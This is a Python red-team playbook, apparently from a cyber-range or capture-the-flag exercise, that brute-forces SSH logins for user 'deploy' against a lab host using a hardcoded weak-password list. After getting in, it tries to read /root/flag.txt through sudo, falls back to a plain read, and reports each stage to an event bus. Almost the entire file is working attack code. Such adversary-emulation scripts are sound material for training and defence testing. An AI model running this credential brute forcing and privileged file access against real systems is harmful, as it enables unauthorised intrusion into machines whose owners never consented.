"""Path A — SSH 약한 비밀번호를 통한 원격 접속 (T1110.001 + T1021.004).

실행: python -m playbooks.A
환경변수: TARGET_HOST, REDIS_HOST, CAMPAIGN_ID, ROUND_NUM
"""

from __future__ import annotations

import os
import sys
import time

import paramiko

from lib.event_bus import publish

TARGET = os.environ.get("TARGET_HOST", "10.66.10.20")
PORT = 22
USERNAME = "deploy"

WORDLIST = [
    "admin", "root", "1234", "password", "deploy",
    "letmein", "welcome", "changeme", "password1",
    "password123", "deploy123", "ubuntu", "test",
]

ATTEMPT_MODE = os.environ.get("ATTEMPT_MODE", "attack")


def try_ssh(host: str, user: str, passwd: str, timeout: float = 5.0) -> paramiko.SSHClient | None:
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(host, port=PORT, username=user, password=passwd, timeout=timeout)
        return client
    except (paramiko.AuthenticationException, paramiko.SSHException, OSError):
        return None


def brute_force() -> tuple[paramiko.SSHClient | None, str]:
    publish("red.attempt.started", {"attempt": ATTEMPT_MODE, "path": "A"})

    for pw in WORDLIST:
        print(f"[red] trying {USERNAME}:{pw}")
        client = try_ssh(TARGET, USERNAME, pw)
        if client:
            print(f"[red] SUCCESS — {USERNAME}:{pw}")
            return client, pw
        time.sleep(0.3)

    return None, ""


def try_objective(client: paramiko.SSHClient, password: str) -> str | None:
    """sudo로 /root/flag.txt 읽기 시도."""
    stdin, stdout, stderr = client.exec_command("sudo cat /root/flag.txt", timeout=5)
    stdin.write(password + "\n")
    stdin.flush()
    flag = stdout.read().decode().strip()
    err = stderr.read().decode().strip()
    if flag and not err:
        return flag
    # sudo 실패 시 직접 시도
    _, stdout, stderr = client.exec_command("cat /root/flag.txt", timeout=5)
    flag = stdout.read().decode().strip()
    return flag if flag else None


if __name__ == "__main__":
    print(f"[red] Path A — SSH brute force against {TARGET}")
    print(f"[red] mode={ATTEMPT_MODE}")

    client, found_pw = brute_force()

    if not client:
        publish("red.stage.result", {
            "path": "A", "stage": "initial_access", "ok": False,
            "detail": "인증 실패 반복",
        })
        publish("red.done", {"summary": "초기 침투 실패"})
        print("[red] FAILED — no valid credential found")
        sys.exit(1)

    publish("red.foothold", {
        "host": "ubuntu-arena", "user": USERNAME,
        "uid": 1000, "path": "A",
    })

    flag = try_objective(client, found_pw)
    if flag:
        publish("red.objective", {"objective": "arena.root", "flag": flag})
        print(f"[red] FLAG={flag}")
    else:
        print("[red] foothold obtained but flag not reachable (no root)")

    client.close()
    publish("red.done", {"summary": "SSH brute force 완료" + (" — 목표 달성" if flag else " — flag 미획득")})
    print("[red] done")
